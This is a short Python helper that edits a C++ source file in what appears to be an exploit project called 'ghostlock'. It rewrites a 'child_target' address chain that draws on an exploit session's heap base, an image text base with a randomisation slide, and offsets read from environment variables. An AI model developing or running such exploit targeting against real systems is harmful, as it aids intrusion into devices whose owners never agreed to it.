p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
lines = open(p, encoding='utf-8', newline='').read().split('\n')

start = next(i for i, l in enumerate(lines) if l.strip() == 'const uint64_t child_target =')
# find the terminating line of the chain
end = start
while not lines[end].rstrip().endswith(';'):
    end += 1

block = [
    '            const uint64_t child_target =',
    '                    std::getenv("GLK_TARGET_PAGE_OFF") != nullptr',
    '                        ? static_cast<uint64_t>(',
    '                                  session::g_exploit_session.heap.current.base) +',
    '                                  env_off("GLK_TARGET_PAGE_OFF", 0xE60ULL)',
    '                    : std::getenv("GLK_TARGET_RAW") != nullptr',
    '                        ? env_off("GLK_TARGET_RAW", 0xdead000000002000ULL)',
    '                    : std::getenv("GLK_TARGET_IMAGE") != nullptr',
    '                        ? static_cast<uint64_t>(',
    '                                  ::ghostlock::target::address::kImageTextBase) +',
    '                                  static_cast<uint64_t>(slide_for_target) +',
    '                                  env_off("GLK_SLIDE_ADJ", 0ULL) +',
    '                                  env_off("GLK_TARGET_OFF", 0x03b97708ULL)',
    '                    : clean_alias(env_off("GLK_TARGET_OFF", 0x03b97708ULL));',
]
lines[start:end + 1] = block
open(p, 'w', encoding='utf-8', newline='').write('\n'.join(lines))
print('child_target chain repaired')
